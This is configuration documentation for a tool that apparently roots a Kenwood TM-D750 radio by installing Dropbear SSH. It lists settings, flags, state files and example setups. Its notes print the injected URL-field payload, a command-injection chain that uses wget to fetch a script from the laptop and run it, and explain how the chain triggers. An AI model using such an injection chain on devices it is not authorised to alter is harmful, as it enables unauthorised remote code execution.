# Configuration

You do not need a configuration file. The defaults work for a typical setup:
one radio on USB, the radio and computer on the same LAN, and the default SSH
key. Use the settings below when your setup differs.

## How settings are chosen

Each setting can come from four places. From highest to lowest priority:

1. Command line flags.
2. Environment variables named `TMD750_LINUX_<SETTING>`.
3. The configuration file.
4. Built-in defaults.

A higher source overrides a lower one. For example, `--laptop-ip` overrides
`TMD750_LINUX_LAPTOP_IP`, which overrides `laptop_ip` in the configuration
file.

Use `--config <PATH>` (a global flag) to read a specific configuration file
instead of the default path. Use `tmd750-linux config --print-default` to
print the example configuration, and `tmd750-linux config --init` to write it
to the configuration path if the file does not exist yet. Running
`tmd750-linux config` with no flags prints the effective configuration and
the resolved config path, state directory and identity.

## Settings

| Setting | Config key | Environment variable | CLI flag | Default | Meaning |
| --- | --- | --- | --- | --- | --- |
| USB port | `port` | `TMD750_LINUX_PORT` | `--port <PATH>` | automatic | Serial port for the radio. Automatic prefers the main unit and falls back to the panel port. |
| Laptop IP | `laptop_ip` | `TMD750_LINUX_LAPTOP_IP` | `--laptop-ip <IP>` | default route address | IPv4 address the radio uses to reach your computer. |
| Radio IP | `radio_ip` | `TMD750_LINUX_RADIO_IP` | `--radio-ip <IP>` | from the HTTP request, then ARP | SSH address used for verification and status. For `status` and `uninstall`, an explicit value takes precedence over the address recorded in the state file; `install` also tries it as an SSH candidate. |
| SSH identity | `identity` | `TMD750_LINUX_IDENTITY` | `--identity <PATH>` | `~/.ssh/tmd750-linux_ed25519` | Private key to use and install. Generated if missing; never overwritten. The path is recorded in the state and used by `status` and `uninstall` unless overridden. |
| Probe URL | `probe_url` | `TMD750_LINUX_PROBE_URL` | `--probe-url <URL>` | `http://<laptop-ip>:<http-port>/x` | First URL in the injected payload. It must start with `http://` or `https://` and is shell-quoted in the payload. |
| HTTP port | `http_port` | `TMD750_LINUX_HTTP_PORT` | `--http-port <PORT>` | `0` (automatic) | Port for the installer's local HTTP server. `0` picks a free port. |
| SSH port | `ssh_port` | `TMD750_LINUX_SSH_PORT` | `--ssh-port <PORT>` | `22` | Port Dropbear listens on and the port used for SSH checks. Recorded in the state and used by `status` and `uninstall` unless overridden. |
| State directory | `state_dir` | `TMD750_LINUX_STATE_DIR` | `--state-dir <PATH>` | platform data directory | Where the state file, backups and known hosts file are stored. |
| Timeout | `timeout_seconds` | `TMD750_LINUX_TIMEOUT_SECONDS` | `--timeout <SECONDS>` | `120` | How long to wait for the radio's HTTP request and other waits. SSH waits after a reboot or USB read use at least 600 seconds (10 minutes) because QuickBoot shutdown can take several minutes. |
| Reboot verification | `verify_reboot` | `TMD750_LINUX_VERIFY_REBOOT` | `--no-reboot` (sets false) | `true` | Reboot over SSH and verify the root login and Dropbear restart. The QuickBoot shutdown can take several minutes and does not happen every time; the radio may stay off. Press the power button after the microphone LEDs turn off. The installer prints this instruction and waits at least 600 seconds (10 minutes) for SSH. Use `--no-reboot` to skip the reboot when you will not be at the radio. |
| Restore URL | `restore_url` | `TMD750_LINUX_RESTORE_URL` | `--keep-url` (sets false) | `true` | Write the original XLX URL back after the install. |
| Host key mode | `host_key` | `TMD750_LINUX_HOST_KEY` | `--host-key <generate\|bundle>` | `generate` | Generate a unique host key per radio, or keep the bundled host key. |
| MY callsign | `callsign` | `TMD750_LINUX_CALLSIGN` | `--callsign <CALLSIGN>` | unset; installer default `N0CALL A` | Menu 651 DV Gateway MY Callsign. 1 to 7 uppercase ASCII letters and digits, padded with spaces to seven characters, optionally followed by an eighth-character suffix A-Z except G, I and S. A supplied value replaces the existing value; the default applies when the radio has no valid value. |
| Gateway callsign | `gateway_callsign` | `TMD750_LINUX_GATEWAY_CALLSIGN` | `--gateway-callsign <CALLSIGN>` | unset; derived from the MY callsign with a different suffix (`N0CALL B` for the default) | Menu 660 Gateway Callsign. 1 to 7 uppercase ASCII letters and digits, padded with spaces to seven characters, followed by an eighth-character suffix A-Z except G, I and S, and a supplied suffix must differ from the MY callsign suffix. A supplied value replaces the existing value; the default applies when the radio has no valid value. |
| Repeater server | `repeater_server` | `TMD750_LINUX_REPEATER_SERVER` | `--repeater-server <HOST>` | unset; installer default `dstargateway.org` | Menu 661 Gateway RPT Server. A supplied value replaces the existing value; the default applies when the radio has no valid value. |
| WLAN SSID | `wlan_ssid` | `TMD750_LINUX_WLAN_SSID` | `--wlan-ssid <SSID>` | unset | Menu 711 access point SSID. Alone, updates or enables an existing matching SSID; adding to the first empty slot needs a password for non-open security or `wlan_security` `open`. With `wlan_password` or `wlan_security`, updates the matching SSID or the first empty slot and enables it. |
| WLAN password | `wlan_password` | `TMD750_LINUX_WLAN_PASSWORD` | `--wlan-password <PASSWORD>` | unset | Menu 711 access point password. Alone, updates the first usable network; with `wlan_ssid`, updates the matching SSID or the first empty slot; enables it. |
| WLAN security | `wlan_security` | `TMD750_LINUX_WLAN_SECURITY` | `--wlan-security <MODE>` | unset; installer default `wpa2-wpa3` for a new slot | Menu 711 security mode: `wpa2`, `wpa2-wpa3`, `wpa3` or `open`. Alone, updates the first usable network; with `wlan_ssid`, updates the matching SSID or the first empty slot; enables it. The default applies only to a new slot. |
| Verbose output | `verbose` | `TMD750_LINUX_VERBOSE` | `-v`, `--verbose` | `false` | Print HTTP requests (method, path, peer, status) and commands exchanged with the radio. |

Notes:

- `--no-reboot` and `--keep-url` are flags that set `verify_reboot` and
  `restore_url` to false. In the configuration file and environment, use
  `true` or `false`; the environment also accepts `1`/`yes`/`on` and
  `0`/`no`/`off`.
- `--ssh-port` changes the port in the Dropbear unit. Set it before the first
  install, or rerun `install` to update the unit; a reinstall restarts Dropbear
  so the configured port takes effect. The printed SSH command and `status`
  use the same port. The port is recorded in the state file, and `status` and
  `uninstall` use it unless `--ssh-port` or the environment or config file sets
  another value.
- `--http-port` only affects the temporary HTTP server during install. If you
  set a fixed port, allow inbound TCP on that port through your firewall.
- `--probe-url` is shell-quoted with single quotes in the payload, and the
  whole payload must be at most 96 printable ASCII characters. The payload is
  `'<probe-url>';wget -qO /tmp/p http://<laptop-ip>:<http-port>/p;. /tmp/p`.
  Spaces, `&` and apostrophes in the probe URL are safe because of the
  quoting.
- The configuration file is validated after command line and environment
  overrides are applied, so an override can replace an invalid file value.
- The environment variables are read by `install`, `status`, `uninstall`,
  `restore-url` and `config` for the settings they use. A command line flag
  skips parsing the matching environment variable, and a command ignores
  environment variables for settings it does not use. Path, probe URL,
  callsign, gateway callsign, repeater server, WLAN SSID and WLAN password
  environment values keep surrounding whitespace; numeric, boolean, IP,
  host-key and `wlan_security` values are trimmed. Flags that a command does
  not accept are rejected by the command line parser.
- `timeout_seconds` must be between 1 and 86400.
- `probe_url` must start with `http://` or `https://` and fit the 96-byte
  printable ASCII URL field. The payload adds the command loop, so the full
  payload must also fit 96 bytes; the installer checks that before writing.
- `tmd750-linux config` prints round-trippable TOML without `config_path`;
  the config path is printed on its own line. `config --init` and
  `config --print-default` conflict. `--init` refuses a path that exists but
  is not a file.
- `status` exits 0 only when the radio is found and SSH succeeds; otherwise it
  prints the report and exits 1.
- In the configuration file, `host_key` and `wlan_security` values are
  lowercase (`generate`/`bundle` and `wpa2`/`wpa2-wpa3`/`wpa3`/`open`). The
  environment variables and `--host-key` and `--wlan-security` accept either
  case.
- Supplied `callsign`, `gateway_callsign` and `repeater_server` values replace
  existing valid values on the radio. Defaults fill missing or invalid values.
  Whitespace-only `callsign`, `gateway_callsign` and `repeater_server` values
  resolve as unset. Callsigns are 1 to 7 uppercase ASCII letters and digits,
  padded with spaces to seven characters; the MY callsign may omit the
  eighth-character suffix, and a suffix must be A-Z except G, I and S. A
  supplied `gateway_callsign` suffix must differ from the MY callsign suffix;
  an equal suffix is a blocker.
  Menu 662 becomes `Global` if unrecognized, Menu 986 becomes `USB (Panel)` if
  unrecognized, and Menu 664, 710 and 980 are forced to `Auto Update`, `On` and
  `COM+AF In/Out`.
- Menu 650 (DV Gateway Mode) accepts `Off`, `Direct Mode` and `Terminal Mode`.
  `Off` is required; `Direct Mode` and `Terminal Mode` are blockers because
  programming-mode writes require Off. The installer collects every blocker
  and prints them together; it writes nothing if any blocker remains.
- Menu 711 uses an existing enabled, usable network when no WLAN values are
  supplied. Supplied `wlan_ssid` alone updates or enables an existing matching
  SSID; adding to the first empty slot needs a password for non-open security
  or `wlan_security` `open`. Supplied `wlan_password` or `wlan_security` alone
  updates the first usable network. With no usable network and no credentials,
  the installer reports a blocker. A full access point list is a blocker only
  when adding a new network whose SSID is not already present. A non-open
  network (`wpa2`, `wpa2-wpa3` or `wpa3`) requires a non-empty password; a
  missing password is a blocker, and an existing non-open network with an empty
  password is not usable. Whitespace in `wlan_ssid` and `wlan_password` is
  preserved.
- `wlan_security` values are `wpa2`, `wpa2-wpa3`, `wpa3` and `open`. The
  default `wpa2-wpa3` applies only to a new slot; an existing slot keeps its
  security unless `wlan_security` is supplied.
- `install --check` reads the radio's settings in programming mode, prints the
  planned changes and blockers, and exits 0 only when the radio is ready. It
  writes nothing, but the radio restarts after the programming-mode read.

## Command line flags by command

Global flags, accepted by every command:

| Flag | Meaning |
| --- | --- |
| `--config <PATH>` | Use this configuration file instead of the default path |
| `-v`, `--verbose` | Print HTTP requests and commands |

`tmd750-linux install`:

| Flag | Meaning |
| --- | --- |
| `--port <PATH>` | USB serial port |
| `--laptop-ip <IP>` | IPv4 address the radio reaches |
| `--radio-ip <IP>` | SSH address for verification |
| `--identity <PATH>` | SSH private key to use and install |
| `--probe-url <URL>` | First URL in the injected payload |
| `--http-port <PORT>` | Local HTTP server port |
| `--ssh-port <PORT>` | Dropbear listening port |
| `--state-dir <PATH>` | State and backup directory |
| `--timeout <SECONDS>` | Wait timeout; SSH waits after a reboot or USB read use at least 600 seconds (10 minutes) |
| `--no-reboot` | Skip the final reboot and verification; power-cycle the radio yourself |
| `--keep-url` | Leave the injected URL in the radio |
| `--host-key <generate\|bundle>` | Host key mode |
| `--callsign <CALLSIGN>` | Menu 651 MY callsign; replaces the existing value |
| `--gateway-callsign <CALLSIGN>` | Menu 660 Gateway Callsign; replaces the existing value |
| `--repeater-server <HOST>` | Menu 661 Gateway RPT Server; replaces the existing value |
| `--wlan-ssid <SSID>` | Menu 711 SSID to add, update or enable |
| `--wlan-password <PASSWORD>` | Menu 711 password; alone updates the first usable network |
| `--wlan-security <MODE>` | Menu 711 security mode: `wpa2`, `wpa2-wpa3`, `wpa3` or `open`; alone updates the first usable network |
| `--check` | Print planned changes and blockers without writing to the radio; reads settings in programming mode, so the radio restarts; exit 0 only when ready |

`tmd750-linux status` and `tmd750-linux uninstall`:

| Flag | Meaning |
| --- | --- |
| `--port <PATH>` | USB serial port |
| `--radio-ip <IP>` | SSH address |
| `--identity <PATH>` | SSH private key |
| `--ssh-port <PORT>` | SSH port |
| `--state-dir <PATH>` | State and backup directory |

`tmd750-linux restore-url`:

| Flag | Meaning |
| --- | --- |
| `--port <PATH>` | USB serial port |
| `--state-dir <PATH>` | State and backup directory |

`tmd750-linux config`:

| Flag | Meaning |
| --- | --- |
| `--init` | Write the example configuration to the configuration path if it is missing |
| `--print-default` | Print the example configuration to standard output |

With neither flag, `config` prints the effective configuration and the
resolved paths.

## File locations

### Configuration file

The default configuration path is the platform configuration directory:

| System | Default configuration path |
| --- | --- |
| Linux | `$XDG_CONFIG_HOME/tmd750-linux/config.toml`, or `~/.config/tmd750-linux/config.toml` |
| macOS | `~/Library/Application Support/tmd750-linux/config.toml` |
| Windows | `%APPDATA%\tmd750-linux\config.toml` |

The file is optional. If the default file does not exist, the defaults and
environment variables apply. An explicit `--config <PATH>` file must exist;
a missing explicit file is an error. Unknown keys in the file are rejected,
so a typo does not pass silently.

### State directory

The default state directory is the platform data directory:

| System | Default state directory |
| --- | --- |
| Linux | `$XDG_DATA_HOME/tmd750-linux`, or `~/.local/share/tmd750-linux` |
| macOS | `~/Library/Application Support/tmd750-linux` |
| Windows | `%LOCALAPPDATA%\tmd750-linux` |

The state directory holds:

- the `state.json` file, with the radio identity, key path, SSH port, original
  URL bytes, installed and added file lists, p19 backup directory path,
  original `/etc/passwd` text and host key fingerprint;
- the `.d750` backups saved by each MCP write;
- a dedicated `known_hosts` file used by the installer's SSH checks.

The state directory is created with mode 700 on Unix, and `state.json` and its
temporary file are written with mode 600. The temporary file has a unique name
and is renamed into place. The p19 file backups are kept on the radio under
`/etc/dropbear.backup-<timestamp>-<pid>-<counter>/`, not in the state
directory; the state records that path in `p19_backup_dir`.

Keep the state directory private to your user account. It contains the
original URL bytes, the original `/etc/passwd` text and the paths to your key,
but no private key material.

### SSH key

The default private key is `~/.ssh/tmd750-linux_ed25519` and the public key is
`~/.ssh/tmd750-linux_ed25519.pub`. The installer creates an ed25519 key if the
private key is missing and never overwrites an existing key. The public key
comment is `tmd750-linux`.

## Example configuration file

`tmd750-linux config --print-default` prints the exact example for your
version. A typical file looks like this:

```toml
# tmd750-linux configuration
#
# Every setting is optional. The commented values are examples; the defaults
# are described in each comment. Empty strings for port, probe_url, identity,
# state_dir, wlan_ssid, and wlan_password resolve as unset. Whitespace-only
# callsign, gateway_callsign, and repeater_server values resolve as unset,
# while whitespace in wlan_ssid and wlan_password is preserved.
# Copy this text to the configuration file path printed by
# `tmd750-linux config`, or run `tmd750-linux config --init` to write it.

# USB serial port of the radio. Omit or leave empty to select the main unit.
# port = "/dev/cu.usbmodem1101"

# IPv4 address of the laptop that the radio can reach. Omit to use the
# default route.
# laptop_ip = "192.168.1.10"

# IPv4 address of the radio for SSH. Omit to use the address observed by the
# HTTP server.
# radio_ip = "192.168.1.42"

# Private SSH key to use and install. Omit or leave empty to use
# ~/.ssh/tmd750-linux_ed25519.
# identity = "/home/you/.ssh/tmd750-linux_ed25519"

# First URL in the injected payload. It must start with http:// or https://.
# Omit or leave empty to use http://<laptop-ip>:<port>/x.
# probe_url = "http://192.168.1.10:8000/x"

# Port of the laptop HTTP server. Zero selects an ephemeral port.
# http_port = 0

# Port of the Dropbear SSH server on the radio.
# ssh_port = 22

# Directory for the state file and backups. Omit or leave empty to use the
# platform data directory.
# state_dir = "/home/you/.local/share/tmd750-linux"

# Seconds to wait for the radio to contact the laptop. 1 to 86400.
# timeout_seconds = 120

# Reboot the radio and verify SSH again after the install.
# verify_reboot = true

# Restore the original URL field after the install.
# restore_url = true

# How the radio's SSH host key is provided: "generate" or "bundle".
# host_key = "generate"

# Radio callsign written to the radio. Omit to keep the radio's value or use
# the installer default.
# callsign = "N0CALL A"

# Gateway callsign written to the radio. Omit to derive it from the callsign
# or use the installer default.
# gateway_callsign = "N0CALL B"

# Repeater server hostname written to the radio. Omit to keep the radio's
# value or use dstargateway.org.
# repeater_server = "dstargateway.org"

# WLAN SSID written to the radio's access point list. Omit to keep the
# radio's usable network.
# wlan_ssid = "my-network"

# WLAN password written to the radio's access point list.
# wlan_password = "my-password"

# WLAN security mode: "wpa2", "wpa2-wpa3", "wpa3", or "open".
# wlan_security = "wpa2-wpa3"

# Print HTTP requests and commands.
# verbose = false
```

## Common custom setups

### The computer has several network interfaces

Pick the address on the network the radio uses:

```sh
tmd750-linux install --laptop-ip 192.168.1.10
```

Find the address with `ipconfig getifaddr en0` on macOS, `ip -4 addr` on
Linux, or `ipconfig` on Windows.

### Use an existing SSH key

```sh
tmd750-linux install --identity ~/.ssh/my_radio_key
```

The installer installs the matching public key and prints the command with
`-i ~/.ssh/my_radio_key`. If the key does not exist, it generates one at that
path.

### Use a fixed HTTP port

```sh
tmd750-linux install --http-port 8080
```

Allow inbound TCP 8080 on your firewall. The default port `0` lets the
operating system pick a free port, which is usually simpler.

### Use a different SSH port

```sh
tmd750-linux install --ssh-port 2222
```

The Dropbear unit listens on 2222 and the printed command becomes:

```sh
ssh -p 2222 -i ~/.ssh/tmd750-linux_ed25519 root@192.168.1.42
```

Rerun `install --ssh-port 2222` on an existing install to update the unit and
restart Dropbear on the configured port.

### Skip the reboot and verification

```sh
tmd750-linux install --no-reboot
```

The installer skips the reboot and stops after the URL restore, then prints
the SSH command. Power-cycle the radio yourself; if it shuts down, wait for
the microphone LEDs to turn off, press the power button if needed, and run
`tmd750-linux status` to verify.

### Keep the temporary URL

```sh
tmd750-linux install --keep-url
```

Useful for debugging the command channel. The radio will contact your
computer whenever `ircddbgatewayd` starts until you run
`tmd750-linux restore-url` or restore the URL from the radio menu.

### Use a custom probe URL

```sh
tmd750-linux install --probe-url https://example.com/xlx_hostfile.txt
```

The first URL in the payload becomes the probe URL. The rest of the payload
still points at your computer. Keep the whole payload at or under 96 bytes.
The probe URL must return HTTP 200 for the `;` chain to run.

### Store state in a custom directory

```sh
tmd750-linux install --state-dir /path/to/state
```

Use the same `--state-dir` for `status`, `uninstall` and `restore-url`.

### Choose the host key mode

```sh
tmd750-linux install --host-key generate
tmd750-linux install --host-key bundle
```

`generate` (the default) removes an existing bundled host key before the first
start, so `dropbear -R` creates a unique host key on each radio. A unique
generated key is preserved across reinstalls. `bundle` overwrites the host key
with the one shipped in `bundle/dropbear_ed25519_host_key`, which gives every
radio the same host key. The installer records and prints the fingerprint in
the state file either way and refreshes the dedicated `known_hosts` entry when
the key changes.

### Supply D-STAR and WLAN settings

```sh
tmd750-linux install \
  --callsign "N0CALL A" \
  --gateway-callsign "N0CALL B" \
  --repeater-server dstargateway.org \
  --wlan-ssid MyNetwork \
  --wlan-password secret \
  --wlan-security wpa2-wpa3
```

Supplied `--callsign`, `--gateway-callsign` and `--repeater-server` values
replace existing valid values on the radio; defaults fill missing or invalid
values. Callsigns are 1 to 7 uppercase ASCII letters and digits, padded with
spaces to seven characters; the MY callsign may omit the eighth-character
suffix, and a suffix must be A-Z except G, I and S. A supplied
`--gateway-callsign` suffix must differ from the MY callsign suffix. Supplied
WLAN values update Menu 711:
`--wlan-ssid` alone updates or enables an existing matching SSID; adding to
the first empty slot needs a password for non-open security or
`--wlan-security open`. `--wlan-password` or `--wlan-security` alone updates
the first usable network. When Menu 711 has no usable network, supply
`--wlan-ssid` and `--wlan-password` so the installer can add or update a slot
and enable it. A non-open network (`wpa2`, `wpa2-wpa3` or `wpa3`) requires a
non-empty password; a missing password is a blocker, and an existing non-open
network with an empty password is not usable.

### Preview the install without writing

```sh
tmd750-linux install --check
```

`--check` reads the radio's settings in programming mode, prints the planned
changes and every blocker, and exits 0 only when the radio is ready. It does
not write the URL, settings, or p19 files, but the radio restarts after the
programming-mode read.

### Put settings in the environment

```sh
export TMD750_LINUX_LAPTOP_IP=192.168.1.10
export TMD750_LINUX_VERBOSE=true
tmd750-linux install
```

### Use a configuration file

```sh
tmd750-linux config --init
$EDITOR ~/.config/tmd750-linux/config.toml
tmd750-linux install
```

`--init` does not overwrite an existing file; it prints the existing path
instead.

Or keep a file elsewhere and select it explicitly:

```sh
tmd750-linux --config ./radio.toml install
```
